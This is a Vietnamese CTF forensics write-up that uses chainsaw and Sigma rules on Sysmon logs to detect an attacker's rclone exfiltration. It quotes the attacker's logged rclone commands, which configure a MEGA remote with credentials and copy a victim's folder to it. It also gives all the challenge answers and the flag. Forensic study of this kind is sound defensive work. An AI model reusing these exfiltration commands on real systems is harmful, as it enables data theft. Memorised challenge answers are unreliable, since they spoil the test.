---
title: "Packet Cyclone"
description: "Pandora's friend and partner, Wade, is the one that leads the investigation into the relic's location. Recently, he noticed some weird traffic coming from his..."
pubDate: 2026-04-04
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Easy"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Easy"
cover: "/images/covers/htb.jpg"
---

### 1. Analysis
* **Given:** một folder tên `Logs` và một folder tên `sigma_rules`
* **Description:** Bạn và đồng sự của Pandora là Wade chịu trách nhiệm dẫn đầu cuộc điều tra tìm vị trí của cổ vật. Gần đây anh ấy phát hiện một số traffic bất thường phát ra từ máy mình, khiến anh nghi ngờ máy đã bị xâm nhập. Sau khi kiểm tra nhanh, nỗi lo đó đã thành sự thật. Giờ Pandora muốn xem liệu attacker có tạo ra traffic đáng ngờ đó trong giai đoạn exfiltration hay không. Pandora tin rằng kẻ tấn công đã dùng rclone để tuồn nghiên cứu của Wade lên cloud. Sử dụng công cụ "chainsaw" và các sigma rules được cung cấp, bạn có thể phát hiện việc sử dụng rclone từ event logs của Sysmon không? Để lấy flag, hãy kết nối tới dịch vụ docker và trả lời đúng toàn bộ câu hỏi.
* **Hints:**   
    * Không có gợi ý

### 2. Investigation
#### POCHITA THE CHAINSAW DEVILLLL
Theo thông tin từ đề bài, bài này hướng ta cài đặt công cụ tên là `chainsaw`. Bạn có thể tải `chainsaw` tại đây: [chainsaw](https://github.com/WithSecureLabs/chainsaw). Vì mình dùng `WSL` nên mình cài bản `chainsaw_aarch64-unknown-linux-gnu.tar.gz` cho bài này.

Về cơ bản, chainsaw là một công cụ đọc `Windows Event Logs` rất mạnh. Nó săn tìm các hoạt động độc hại bằng cách đối chiếu các bản ghi log với bộ quy tắc phát hiện gọi là `Sigma` rules. Thông thường bạn sẽ cần tải bộ sigma rules từ [Sigma Rules](https://github.com/SigmaHQ/sigma). Nhưng bài này đã cho sẵn cả `sigma_rules` và `Logs` nên ta không cần tải thêm rule nào khác.

Câu lệnh Linux để chạy `chainsaw` có dạng như sau:

```bash
<your_path_to_chainsaw/chainsaw> hunt <your_path_to_log_folder> -s <your_path_to_sigma_rules_folder> --mapping <your_path_to_chainsaw/mappings/sigma-event-logs-all.yml>
```

![](/images/posts/packet-cyclone/2026-04-04_19-48.png)

```bash
┌─────────────────────┬────────────────────────────┬───────┬───────────────────────┬──────────┬───────────┬─────────────────┬──────────────────────┐
│      timestamp      │         detections         │ count │ Event.System.Provider │ Event ID │ Record ID │    Computer     │      Event Data      │
├─────────────────────┼────────────────────────────┼───────┼───────────────────────┼──────────┼───────────┼─────────────────┼──────────────────────┤
│ 2023-02-24 15:35:07 │ ‣ Rclone Execution via     │ 1     │ Microsoft-Windows-Sy  │ 1        │ 76        │ DESKTOP-UTDHED2 │ Image: C:\Users\wade │
│                     │ Command Line or PowerShell │       │ smon                  │          │           │                 │ \AppData\Local\Temp\ │
│                     │                            │       │                       │          │           │                 │ rclone-v1.61.1-windo │
│                     │                            │       │                       │          │           │                 │ ws-amd64\rclone.exe  │
│                     │                            │       │                       │          │           │                 │ RuleName: '-'        │
│                     │                            │       │                       │          │           │                 │ Description: Rsync f │
│                     │                            │       │                       │          │           │                 │ or cloud storage     │
│                     │                            │       │                       │          │           │                 │ OriginalFileName: rc │
│                     │                            │       │                       │          │           │                 │ lone.exe             │
│                     │                            │       │                       │          │           │                 │ TerminalSessionId: 1 │
│                     │                            │       │                       │          │           │                 │ ParentCommandLine: ' │
│                     │                            │       │                       │          │           │                 │ "C:\Windows\System32 │
│                     │                            │       │                       │          │           │                 │ \WindowsPowerShell\v │
│                     │                            │       │                       │          │           │                 │ 1.0\powershell.exe"  │
│                     │                            │       │                       │          │           │                 │ '                    │
│                     │                            │       │                       │          │           │                 │ Product: Rclone      │
│                     │                            │       │                       │          │           │                 │ Company: https://rcl │
│                     │                            │       │                       │          │           │                 │ one.org              │
│                     │                            │       │                       │          │           │                 │ ParentProcessId: 588 │
│                     │                            │       │                       │          │           │                 │ 8                    │
│                     │                            │       │                       │          │           │                 │ ParentUser: DESKTOP- │
│                     │                            │       │                       │          │           │                 │ UTDHED2\wade         │
│                     │                            │       │                       │          │           │                 │ LogonGuid: 10DA3E43- │
│                     │                            │       │                       │          │           │                 │ D892-63F8-4B6D-03000 │
│                     │                            │       │                       │          │           │                 │ 0000000              │
│                     │                            │       │                       │          │           │                 │ Hashes: SHA256=E9490 │
│                     │                            │       │                       │          │           │                 │ 1809FF7CC5168C1E857D │
│                     │                            │       │                       │          │           │                 │ 4AC9CBB339CA1F6E21DC │
│                     │                            │       │                       │          │           │                 │ CE95DFB8E28DF799961  │
│                     │                            │       │                       │          │           │                 │ ParentProcessGuid: 1 │
│                     │                            │       │                       │          │           │                 │ 0DA3E43-D8D2-63F8-9B │
│                     │                            │       │                       │          │           │                 │ 00-000000000900      │
│                     │                            │       │                       │          │           │                 │ ProcessId: 3820      │
│                     │                            │       │                       │          │           │                 │ CurrentDirectory: C: │
│                     │                            │       │                       │          │           │                 │ \Users\wade\AppData\ │
│                     │                            │       │                       │          │           │                 │ Local\Temp\rclone-v1 │
│                     │                            │       │                       │          │           │                 │ .61.1-windows-amd64\ │
│                     │                            │       │                       │          │           │                 │ ProcessGuid: 10DA3E4 │
│                     │                            │       │                       │          │           │                 │ 3-D92B-63F8-B100-000 │
│                     │                            │       │                       │          │           │                 │ 000000900            │
│                     │                            │       │                       │          │           │                 │ CommandLine: '"C:\Us │
│                     │                            │       │                       │          │           │                 │ ers\wade\AppData\Loc │
│                     │                            │       │                       │          │           │                 │ al\Temp\rclone-v1.61 │
│                     │                            │       │                       │          │           │                 │ .1-windows-amd64\rcl │
│                     │                            │       │                       │          │           │                 │ one.exe" config crea │
│                     │                            │       │                       │          │           │                 │ te remote mega user  │
│                     │                            │       │                       │          │           │                 │ majmeret@protonmail. │
│                     │                            │       │                       │          │           │                 │ com pass FBMeavdiaFZ │
│                     │                            │       │                       │          │           │                 │ bWzpMqIVhJCGXZ5XXZI1 │
│                     │                            │       │                       │          │           │                 │ qsU3EjhoKQw0rEoQqHyI │
│                     │                            │       │                       │          │           │                 │ '                    │
│                     │                            │       │                       │          │           │                 │ FileVersion: 1.61.1  │
│                     │                            │       │                       │          │           │                 │ User: DESKTOP-UTDHED │
│                     │                            │       │                       │          │           │                 │ 2\wade               │
│                     │                            │       │                       │          │           │                 │ LogonId: '0x36d4b'   │
│                     │                            │       │                       │          │           │                 │ IntegrityLevel: Medi │
│                     │                            │       │                       │          │           │                 │ um                   │
│                     │                            │       │                       │          │           │                 │ ParentImage: C:\Wind │
│                     │                            │       │                       │          │           │                 │ ows\System32\Windows │
│                     │                            │       │                       │          │           │                 │ PowerShell\v1.0\powe │
│                     │                            │       │                       │          │           │                 │ rshell.exe           │
│                     │                            │       │                       │          │           │                 │ UtcTime: 2023-02-24  │
│                     │                            │       │                       │          │           │                 │ 15:35:07.336         │
├─────────────────────┼────────────────────────────┼───────┼───────────────────────┼──────────┼───────────┼─────────────────┼──────────────────────┤
│ 2023-02-24 15:35:17 │ ‣ Rclone Execution via     │ 1     │ Microsoft-Windows-Sy  │ 1        │ 78        │ DESKTOP-UTDHED2 │ Image: C:\Users\wade │
│                     │ Command Line or PowerShell │       │ smon                  │          │           │                 │ \AppData\Local\Temp\ │
│                     │                            │       │                       │          │           │                 │ rclone-v1.61.1-windo │
│                     │                            │       │                       │          │           │                 │ ws-amd64\rclone.exe  │
│                     │                            │       │                       │          │           │                 │ RuleName: '-'        │
│                     │                            │       │                       │          │           │                 │ Description: Rsync f │
│                     │                            │       │                       │          │           │                 │ or cloud storage     │
│                     │                            │       │                       │          │           │                 │ OriginalFileName: rc │
│                     │                            │       │                       │          │           │                 │ lone.exe             │
│                     │                            │       │                       │          │           │                 │ TerminalSessionId: 1 │
│                     │                            │       │                       │          │           │                 │ ParentCommandLine: ' │
│                     │                            │       │                       │          │           │                 │ "C:\Windows\System32 │
│                     │                            │       │                       │          │           │                 │ \WindowsPowerShell\v │
│                     │                            │       │                       │          │           │                 │ 1.0\powershell.exe"  │
│                     │                            │       │                       │          │           │                 │ '                    │
│                     │                            │       │                       │          │           │                 │ Product: Rclone      │
│                     │                            │       │                       │          │           │                 │ Company: https://rcl │
│                     │                            │       │                       │          │           │                 │ one.org              │
│                     │                            │       │                       │          │           │                 │ ParentProcessId: 588 │
│                     │                            │       │                       │          │           │                 │ 8                    │
│                     │                            │       │                       │          │           │                 │ ParentUser: DESKTOP- │
│                     │                            │       │                       │          │           │                 │ UTDHED2\wade         │
│                     │                            │       │                       │          │           │                 │ LogonGuid: 10DA3E43- │
│                     │                            │       │                       │          │           │                 │ D892-63F8-4B6D-03000 │
│                     │                            │       │                       │          │           │                 │ 0000000              │
│                     │                            │       │                       │          │           │                 │ Hashes: SHA256=E9490 │
│                     │                            │       │                       │          │           │                 │ 1809FF7CC5168C1E857D │
│                     │                            │       │                       │          │           │                 │ 4AC9CBB339CA1F6E21DC │
│                     │                            │       │                       │          │           │                 │ CE95DFB8E28DF799961  │
│                     │                            │       │                       │          │           │                 │ ParentProcessGuid: 1 │
│                     │                            │       │                       │          │           │                 │ 0DA3E43-D8D2-63F8-9B │
│                     │                            │       │                       │          │           │                 │ 00-000000000900      │
│                     │                            │       │                       │          │           │                 │ ProcessId: 5116      │
│                     │                            │       │                       │          │           │                 │ CurrentDirectory: C: │
│                     │                            │       │                       │          │           │                 │ \Users\wade\AppData\ │
│                     │                            │       │                       │          │           │                 │ Local\Temp\rclone-v1 │
│                     │                            │       │                       │          │           │                 │ .61.1-windows-amd64\ │
│                     │                            │       │                       │          │           │                 │ ProcessGuid: 10DA3E4 │
│                     │                            │       │                       │          │           │                 │ 3-D935-63F8-B200-000 │
│                     │                            │       │                       │          │           │                 │ 000000900            │
│                     │                            │       │                       │          │           │                 │ CommandLine: '"C:\Us │
│                     │                            │       │                       │          │           │                 │ ers\wade\AppData\Loc │
│                     │                            │       │                       │          │           │                 │ al\Temp\rclone-v1.61 │
│                     │                            │       │                       │          │           │                 │ .1-windows-amd64\rcl │
│                     │                            │       │                       │          │           │                 │ one.exe" copy C:\Use │
│                     │                            │       │                       │          │           │                 │ rs\Wade\Desktop\Reli │
│                     │                            │       │                       │          │           │                 │ c_location\ remote:e │
│                     │                            │       │                       │          │           │                 │ xfiltration -v'      │
│                     │                            │       │                       │          │           │                 │ FileVersion: 1.61.1  │
│                     │                            │       │                       │          │           │                 │ User: DESKTOP-UTDHED │
│                     │                            │       │                       │          │           │                 │ 2\wade               │
│                     │                            │       │                       │          │           │                 │ LogonId: '0x36d4b'   │
│                     │                            │       │                       │          │           │                 │ IntegrityLevel: Medi │
│                     │                            │       │                       │          │           │                 │ um                   │
│                     │                            │       │                       │          │           │                 │ ParentImage: C:\Wind │
│                     │                            │       │                       │          │           │                 │ ows\System32\Windows │
│                     │                            │       │                       │          │           │                 │ PowerShell\v1.0\powe │
│                     │                            │       │                       │          │           │                 │ rshell.exe           │
│                     │                            │       │                       │          │           │                 │ UtcTime: 2023-02-24  │
│                     │                            │       │                       │          │           │                 │ 15:35:17.516         │
└─────────────────────┴────────────────────────────┴───────┴───────────────────────┴──────────┴───────────┴─────────────────┴──────────────────────┘

[+] 2 Detections found on 2 documents
```
* **Câu hỏi thứ nhất:** `What is the email of the attacker used for the exfiltration process? (for example: name@email.com)`
    * Ở detection đầu tiên, ta thấy dòng command line:
```bash
"C:\Users\wade\AppData\Local\Temp\rclone-v1.61-windows-amd64\rclone.exe" config create remote mega user majmeret@protonmail.com pass FBMeavdiaFZbWzpMqIVhJCGXZ5XXZI1qsU3EjhoKQw0rEoQqHyI
```

* Vậy đáp án là: `majmeret@protonmail.com`

* **Câu hỏi thứ hai:** `What is the password of the attacker used for the exfiltration process? (for example: password123)`
    * Ta đã xác định được password ở câu trước.

* Vậy đáp án là: `FBMeavdiaFZbWzpMqIVhJCGXZ5XXZI1qsU3EjhoKQw0rEoQqHyI`

* **Câu hỏi thứ ba:** `What is the Cloud storage provider used by the attacker? (for example: cloud)`
    * Cấu trúc của lệnh `rclone config create` là:
    ```bash
    rclone config create <name> <type> ...
    ``` 
    * Trong command line phát hiện được, ta thấy cấu hình có tên là `remote`, còn nhà cung cấp lưu trữ là `mega`. Ngoài `mega`, rclone hỗ trợ hơn 40 loại cloud khác nhau như `drive`, `dropbox`, ... bạn có thể đọc thêm về `rclone` tại đây: [rclone](https://rclone.org/)
* Vậy đáp án là: `mega`

* **Câu hỏi thứ tư:** `What is the ID of the process used by the attackers to configure their tool? (for example: 1337)` 
    * Nhìn lại detection đầu tiên (lệnh cấu hình), ta có thể lấy `PID` từ chi tiết log:
    ```bash
    ProcessId: 3820
    ``` 
* Vậy đáp án là: `3820`

* **Câu hỏi thứ năm:** `What is the name of the folder the attacker exfiltrated; provide the full path. (for example: C:\Users\user\folder)`
    * Vì lệnh đầu là lệnh cấu hình, để trả lời câu này ta cần xem detection thứ hai, đây mới là lệnh exfiltrate dữ liệu thực sự:
    ```bash
    "C:\Users\wade\AppData\Local\Temp\rclone-v1.61.1-windows-amd64\rclone.exe" copy C:\Users\Wade\Desktop\Relic_location\ remote:exfiltration -v
    ``` 
    * Cấu trúc của lệnh là:
    ```bash
    rclone copy <file_copied> <config_name:file_to_copy>
    ``` 
* Vậy đáp án là: `C:\Users\Wade\Desktop\Relic_location`

* **Câu hỏi thứ sáu:** `What is the name of the folder the attacker exfiltrated the files to? (for example: exfil_folder)`

    * Ta đã xác định được đáp án ở câu trước.
 
* Vậy đáp án là: `exfiltration`
  
```bash
kittne@DESKTOP-C0H1UVN:/mnt/d/sv_it/htb/Easy/Easy/Packet Cyclone$ nc 154.57.164.69 30561

+----------------+-------------------------------------------------------------------------------+
|     Title      |                                  Description                                  |
+----------------+-------------------------------------------------------------------------------+
| Packet Cyclone |           Pandora's friend and partner, Wade, is the one that leads           |
|                |                  the investigation into the relic's location.                 |
|                |         Recently, he noticed some weird traffic coming from his host.         |
|                |             That led him to believe that his host was compromised.            |
|                | After a quick investigation, his fear was confirmed. Pandora tries now to see |
|                |  if the attacker caused the suspicious traffic during the exfiltration phase. |
|                |             Pandora believes that the malicious actor used rclone             |
|                |                  to exfiltrate Wade's research to the cloud.                  |
|                |     Using the tool chainsaw and many sigma rules that can be found online,    |
|                |   can you detect the usage of rclone from the event logs produced by Sysmon?  |
|                |                 To get the flag, you need to start and connect                |
|                |         to the docker service and answer all the questions correctly.         |
+----------------+-------------------------------------------------------------------------------+

What is the email of the attacker used for the exfiltration process? (for example: name@email.com)
> majmeret@protonmail.com
[+] Correct!

What is the password of the attacker used for the exfiltration process? (for example: password123)
> FBMeavdiaFZbWzpMqIVhJCGXZ5XXZI1qsU3EjhoKQw0rEoQqHyI
[+] Correct!

What is the Cloud storage provider used by the attacker? (for example: cloud)
> mega
[+] Correct!

What is the ID of the process used by the attackers to configure their tool? (for example: 1337)
> 3820
[+] Correct!

What is the name of the folder the attacker exfiltrated; provide the full path. (for example: C:\Users\user\folder)
> C:\Users\Wade\Desktop\Relic_location
[+] Correct!

What is the name of the folder the attacker exfiltrated the files to? (for example: exfil_folder)
> exfiltration
[+] Correct!

[+] Here is the flag: HTB{Rcl0n3_1s_n0t_s0_inn0c3nt_4ft3r_4ll}
```

## 3. Solution
1. **Kết quả:** Flag là `HTB{Rcl0n3_1s_n0t_s0_inn0c3nt_4ft3r_4ll}`
